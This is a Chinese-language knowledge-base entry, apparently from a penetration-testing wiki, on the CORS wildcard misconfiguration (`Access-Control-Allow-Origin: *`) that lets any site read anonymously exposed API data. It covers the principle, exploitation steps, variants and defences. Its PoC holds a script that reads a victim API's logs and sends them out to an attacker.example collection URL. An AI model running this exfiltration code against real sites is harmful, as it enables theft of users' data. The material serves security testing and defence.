---
id: web-generic-cors-wildcard-star-anonymous-read
title: 'CORS 通配符 Access-Control-Allow-Origin: *：任意站点匿名跨域读取接口响应（* 与 Allow-Credentials 不兼容，不能带凭证）'
type: scenario
domain: web
path: web/generic/cors
technique: cors-wildcard-star-anonymous-read
tags:
- cors
- misconfiguration
- wildcard
- access-control-allow-origin
- data-exfiltration
- origin
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:16:00+08:00'
  notes: 'V1340 已对照原文全文与 7 张截图核对：请求 GET /api/v1/logs 改 Origin、响应 ACAO: * + ACAC: true + Set-Cookie、日志 JSON 含 email/username 字段、匿名可读与 * 不能带凭证的规范边界均与原文/截图一致；dedup 与 reflect-origin 卡为不同配置（静态 * 匿名读 vs 反射任意 Origin 带凭证读），append_scenario 成立；原文未给受影响版本，未设置。未实机复现，PoC 为示意。'
url: /docs/web/generic/cors/web-generic-cors-wildcard-star-anonymous-read/
draft: false
kb_aliases:
- CORS 通配符
- 'Access-Control-Allow-Origin: *'
- CORS 任意域可读
- CORS wildcard
- 通配 CORS 错误配置
---

## 一句话结论

服务端把 `Access-Control-Allow-Origin` 设为通配符 `*` 时，浏览器允许任何站点的脚本以不带凭证的方式跨域读取该接口的响应：只要接口在匿名请求下就返回敏感数据（如用户资料、日志），攻击者页面可直接 fetch 读取并外带；即使响应同时带 `Access-Control-Allow-Credentials: true`，按 Fetch 规范浏览器也会拒绝 credentials mode 为 include 的请求，因此该组合不能实现“带受害者 Cookie 的跨域读取”，真正被利用的是接口的匿名可读性。

## 原理

- 同源策略默认禁止脚本读取跨域响应，CORS 通过 `Access-Control-Allow-Origin`（ACAO）声明哪些来源可读；`*` 表示任意 Origin。
- 当 ACAO 为 `*` 且请求不带凭证（XHR 默认 `withCredentials=false`，fetch 默认 `credentials: 'same-origin'`，跨站时不带 Cookie）时，浏览器的 CORS 检查接受通配符，脚本可以读取响应体。
- 按 Fetch/CORS 规范，`*` 只在非凭证请求中被当作通配符；请求 credentials mode 为 include（`withCredentials=true` / `credentials: 'include'`）时，ACAO 必须是具体 Origin，`*` 与 `Access-Control-Allow-Credentials: true` 同时出现会被浏览器判为 CORS 失败。因此 `ACAO: *` + `ACAC: true` 是矛盾配置，不能带受害者 Cookie 跨域读数据。
- 可利用面取决于接口本身的鉴权：若接口在无 Cookie 的匿名请求下就返回敏感数据，则任意站点都能读；原文章截图中的 `/api/v1/logs` 请求未携带 Cookie、响应反而下发 `Set-Cookie`，却返回了包含用户邮箱、用户名等信息的日志 JSON，正是这种匿名可读接口被 `*` 放大的情形。
- 因为不需要受害者会话，攻击者也可以直接匿名请求接口取数，不必依赖受害者访问恶意页面；危害是敏感数据被任意来源读取与外带。

## 触发条件

- 目标接口响应 `Access-Control-Allow-Origin: *`（静态通配或框架/网关默认值）。
- 接口在无凭证请求下即返回敏感数据（匿名可读的用户资料、日志、订单等）。
- 跨域请求为简单请求时可直接发送；非简单请求需预检放行对应方法与头。
- 若接口必须带 Cookie 才返回敏感数据，本配置无法被浏览器带凭证读取，不构成可用的凭证窃取链。

## 利用步骤

1. 探测：对目标接口发送 `Origin: https://attacker.example`，观察响应是否恒为 `Access-Control-Allow-Origin: *`（更换任意 Origin 都返回 `*`，不随 Origin 变化）。
2. 判断是否需要凭证：分别用无 Cookie 请求和带 Cookie 请求对比响应内容；若匿名请求已返回敏感数据，则 `*` 可直接利用；同时注意响应是否带 `Access-Control-Allow-Credentials: true`（该组合对匿名读无影响）。
3. 在攻击者域页面用 XHR/fetch（不带凭证）请求目标接口，读取 responseText 并外带到收集服务器；也可由攻击者服务端匿名直接拉取。
4. 若返回数据需登录态才出现，则 `*` 不可带凭证读取，改去排查 Origin 反射/白名单类配置。
5. 记录响应头与读取到的数据作为证据，验证后停止。

## PoC

```html
<!-- 托管在任意攻击者域：ACAO: * 允许不带凭证读取响应 -->
<script>
fetch('https://victim.example/api/v1/logs')
  .then(r => r.text())
  .then(t => { new Image().src = 'https://attacker.example/collect?d=' + encodeURIComponent(t); });
</script>
```

```http
GET /api/v1/logs HTTP/1.1
Host: victim.example
Origin: https://attacker.example
Content-Length: 2

HTTP/1.1 200 OK
Content-Type: application/octet-stream
Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: *
Set-Cookie: io=<random>

{"objects":[{"username":"victim@example.com","first_name":"...","email":"victim@example.com","log_type":"post_save","model_name":"Project"}]}
```

说明：仅用于授权测试；未对真实站点执行。

## 变体与关联

- 边界：`ACAO: *` 与 `Access-Control-Allow-Credentials: true` 并存时，现代浏览器对 `credentials: 'include'` 的请求判 CORS 失败；文章所述“在恶意域嵌入代码窃取用户敏感信息”实际读取的是匿名可访问的数据。
- 变体：ACAO 不是静态 `*` 而是随请求回显任意 Origin 时，才可能带受害者凭证读取，见 [[web-generic-cors-reflect-origin-credentials-read]]。
- 关联：[[web-generic-cors-wildcard-subdomain-predomain-credentials-read]]——白名单写成子域通配/包含匹配时的 Origin 构造绕过；[[web-generic-cors-null-origin-sandbox-iframe-read]]——放行 `null` 源的等价错误配置。
- 变体：部分框架/API 网关默认对所有响应加 `*`，与无鉴权的内部用户/日志接口叠加时暴露面最大。

## 检测与防御

- 检测：响应头 `Access-Control-Allow-Origin: *` 且 `Access-Control-Allow-Credentials: true` 并存；敏感接口可在无 Cookie、任意 Origin 下被读取；接口日志中出现来源各异的浏览器跨域请求。
- 防御：敏感接口不要返回 `*`；确需跨域时做完整 Origin（scheme+host+port）白名单并仅在命中时回显该 Origin，同时加 `Vary: Origin`；避免 `*` 与 ACAC true 并用；接口必须自行鉴权，不能依赖浏览器同源策略作为访问控制。
- 加固：上线前用不同 Origin 与无 Cookie 客户端审计响应头及返回内容；把匿名可返回的字段收敛为最小集。
